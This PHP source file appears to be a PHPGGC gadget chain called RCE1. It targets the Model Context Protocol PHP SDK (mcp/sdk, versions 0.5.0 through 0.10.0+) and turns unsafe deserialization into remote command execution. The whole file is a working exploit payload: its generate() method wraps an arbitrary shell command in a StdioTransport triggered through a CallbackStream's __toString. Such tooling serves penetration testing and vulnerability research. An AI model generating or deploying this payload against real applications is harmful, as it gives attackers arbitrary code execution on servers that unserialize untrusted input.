<?php

namespace GadgetChain\MCP;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '0.5.0 <= 0.10.0+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'mcp/sdk, the official PHP SDK of the Model Context Protocol. POSIX shell only.
    The command output is not returned. The payload returns once the command has finished.';

    public function generate(array $parameters)
    {
        // connect() only reads the process output in a loop, it never waits for
        // the process itself. The trailing echo is what ends that loop, so the
        // payload returns after the command has run and not before.
        $transport = new \Mcp\Client\Transport\StdioTransport(
            'sh',
            ['-c', 'sh -c "$0" >/dev/null 2>&1; echo x', $parameters['command']]
        );

        return new \Mcp\Server\Transport\CallbackStream([$transport, 'connect']);
    }
}
